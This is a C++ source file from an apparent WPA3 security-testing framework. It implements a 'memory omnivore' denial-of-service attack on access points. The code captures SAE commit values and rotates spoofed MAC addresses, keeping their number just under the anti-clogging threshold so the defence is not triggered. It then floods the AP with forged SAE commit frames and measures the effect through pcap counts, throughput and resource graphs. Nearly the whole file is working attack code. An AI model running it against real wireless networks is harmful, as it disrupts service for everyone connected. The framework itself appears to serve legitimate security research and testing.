#include "attacks/DoS_hard/memory_omnivore/memory_omnivore.h"
#include <filesystem>
#include <unistd.h>
#include <unordered_map>
#include "attacks/DoS_hard/cookie_guzzler/capture_commit_values.h"
#include "attacks/DoS_hard/dos_helpers.h"
#include "attacks/DoS_hard/dos_results.h"
#include "attacks/DoS_soft/bl0ck/bl0ck.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "config/RunStatus.h"
#include "ex_program/external_actors/ExternalConn.h"
#include "ex_program/hostapd/hostapd.h"
#include "ex_program/hostapd/hostapd_helper.h"
#include "logger/log.h"
#include "observer/iperf_wrapper.h"
#include "observer/observers.h"
#include "observer/resource_checker.h"
#include "observer/station_counter.h"
#include "system/firmware/ath9k_htc.h"
#include "system/hw_capabilities.h"

using namespace std;
using namespace std::filesystem;
using namespace chrono;

namespace wpa3_tester::memory_omnivore {
static vector<MacAddr> build_mac_pool(RunStatus &rs, const int pool_size, const bool use_connected_stas) {
	vector<MacAddr> pool;
	const auto attacker_mac = rs.get_actor("attacker").get(SK::mac);
	if(use_connected_stas) {
		pool = dos_helpers::get_connected_stas(rs);
		pool.resize(min(static_cast<int>(pool.size()), pool_size));
		if(static_cast<int>(pool.size()) < pool_size) {
			log(LogLevel::WARNING,
				"Only {} connected STAs available (need {}), padding with random MACs",
				pool.size(),
				pool_size);
			while(static_cast<int>(pool.size()) < pool_size) {
				pool.emplace_back(firmware::get_rotating_ath_masker_mac(attacker_mac));
			}
		} else {
			log(LogLevel::INFO, "Using {} connected STA MACs", pool_size);
		}
		return pool;
	}
	pool.reserve(pool_size);
	for(int i = 0; i < pool_size; ++i) { pool.emplace_back(firmware::get_rotating_ath_masker_mac(attacker_mac)); }
	log(LogLevel::INFO, "Using {} random MACs", pool_size);
	return pool;
}

void run_attack(RunStatus &rs) {
	const ActorPtr attacker = rs.get_actor("attacker");
	const ActorPtr ap = rs.get_actor("ap");
	log(LogLevel::INFO, "Capturing SAE commit values...");
	const auto &att_cfg = rs.config().at("attack_config");
	const int attack_time = att_cfg.at("attack_time_sec");
	const int burst_size = att_cfg.at("burst_size");
	const size_t fps_limit = att_cfg.at("frames_per_second_limit").get<size_t>();
	const int acm_threshold = att_cfg.at("acm_threshold");
	const bool random_dh = att_cfg.at("random_dh_groups");
	const bool use_conn_stas = att_cfg.at("use_connected_stas");
	const string ap_ssid = hostapd::get_ssid(rs, "ap");
	const string ssid = ap_ssid.empty() ? hostapd::get_ssid(rs, "client") : ap_ssid;
	const MacAddr ap_mac = ap.get(SK::mac);
	const ActorPtr gc = rs.get_actor("get_commit");
	auto sae_per_group = random_dh ? cookie_guzzler::get_commit_values_all_groups(rs, attacker.get(SK::iface), ap_mac)
								   : [&]() -> unordered_map<uint16_t, sae_helper::SAEPair> {
		auto s = cookie_guzzler::get_commit_values(
			rs, gc.get(SK::iface), attacker.get(SK::iface), ssid, ap_mac, 30); //TODO hardcoded sae group
		if(!s) { throw run_err("Failed to capture SAE commit values"); }
		return { { s->group_id, std::move(*s) } };
	}();
	if(sae_per_group.empty()) { throw run_err("Failed to capture SAE commit values for any group"); }
	vector<uint16_t> available_groups;
	for(const auto &[gid, sae]: sae_per_group) {
		log(LogLevel::INFO, "Group {}: scalar={}B element={}B", gid, sae.scalar.size(), sae.element.size());
		available_groups.push_back(gid);
	}
	ranges::sort(available_groups);
	// Pool size must stay strictly below ACM threshold
	const int pool_size = max(1, acm_threshold - 1);
	const vector<MacAddr> mac_pool = build_mac_pool(rs, pool_size, use_conn_stas);
	auto [fd, sock_addr] = bl0ck_attack::get_unblocking_socket(attacker.get(SK::iface));
	rs.start_observers();
	log(LogLevel::INFO, "Attack started with {} group(s), pool_size={}", available_groups.size(), pool_size);
	size_t frame_idx = 0;
	interruptible_sleep(seconds(att_cfg.at("sleep_before_sec")));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	dos_helpers::timed_burst(
		fd, sock_addr, attack_time, static_cast<size_t>(burst_size), fps_limit, [&]() -> optional<frame_raw_t> {
			const auto &sta_mac = mac_pool[frame_idx % mac_pool.size()];
			const uint16_t gid =
				random_dh ? available_groups[frame_idx % available_groups.size()] : available_groups.front();
			frame_idx++;
			return optional{ wpa3_tester::sae_helper::make_sae_commit(ap_mac, sta_mac, sae_per_group.at(gid)) };
		});
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	interruptible_sleep(seconds(att_cfg.at("sleep_after_sec")));
	close(fd);
	nlohmann::json result;
	result["frames_sent"] = static_cast<long long>(frame_idx);
	result["attack_time_sec"] = attack_time;
	result["pool_size"] = pool_size;
	result["groups_used"] = static_cast<int>(available_groups.size());
	// Read the actual anti-clogging threshold from UCI (whitebox only).
	// acm_threshold in the yaml is an assumption; the real value may differ.
	if(ap->is_external_WB()) {
		const auto section = ap->get_or(SK::uci_section, ap->get(SK::iface));
		const string uci_val =
			ap->conn->exec("uci -q get wireless." + section + ".sae_anti_clogging_threshold 2>/dev/null", false);
		const string trimmed = [&] {
			string s = uci_val;
			s.erase(s.find_last_not_of(" \t\n\r") + 1);
			return s;
		}();
		if(!trimmed.empty() && trimmed.find_first_not_of("0123456789") == string::npos) {
			const int actual = stoi(trimmed);
			log(LogLevel::INFO, "ACM threshold from UCI: {} (assumed: {})", actual, acm_threshold);
			result["acm_threshold_actual"] = actual;
			if(actual != acm_threshold) {
				log(LogLevel::WARNING,
					"pool_size={} was sized for acm_threshold={} but AP reports {}; "
					"attack {} ACM",
					pool_size,
					acm_threshold,
					actual,
					pool_size < actual ? "avoids" : "TRIGGERS");
			}
		} else {
			log(LogLevel::INFO, "ACM threshold: not set in UCI (using hostapd default, assumed {})", acm_threshold);
			result["acm_threshold_actual"] = nullptr;
		}
	}
	rs.save_result(result);
	ap->disconnect();
}

void stats_attack(const RunStatus &rs) {
	// Count how many SAE Auth frames the AP sent back (monitor pcap).
	// Non-zero means the AP is processing commits; zero means frames were dropped.
	const auto pcap = observer::get_observer_folder(rs, "tshark") / "attacker_capture.pcap";
	if(exists(pcap)) {
		const MacAddr ap_mac = rs.get_actor("ap").get(SK::mac);
		const string cmd = "tshark -r " + pcap.string() +
			" -Y 'wlan.fc.type_subtype==11 && wlan.sa==" + ap_mac.to_string() +
			"'"
			" -T fields -e frame.number 2>/dev/null | wc -l";
		const string out = hw_capabilities::run_cmd_output(vector<string>{ "sh", "-c", cmd });
		const string trimmed = [&] {
			string s = out;
			s.erase(s.find_last_not_of(" \t\n\r") + 1);
			return s;
		}();
		log(LogLevel::INFO, "AP SAE commit responses in pcap: {}", trimmed.empty() ? "0" : trimmed);
	}
	// Iperf graph (throughput timeline).
	const auto iperf_log = observer::get_observer_folder(rs, "iperf3") / "client_iperf3_gen.log";
	if(exists(iperf_log)) { observer::iperf3_graph(iperf_log, "client_iperf3_gen", "client_iperf.png"); }
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	observer::station_counter::create_station_graph(rs, "ap", elements);
	observer::resource_checker::create_graph(rs, rs.get_actor("ap").get(SK::source), elements);
	dos_results::add_ack_fail_stats(rs);
}
}
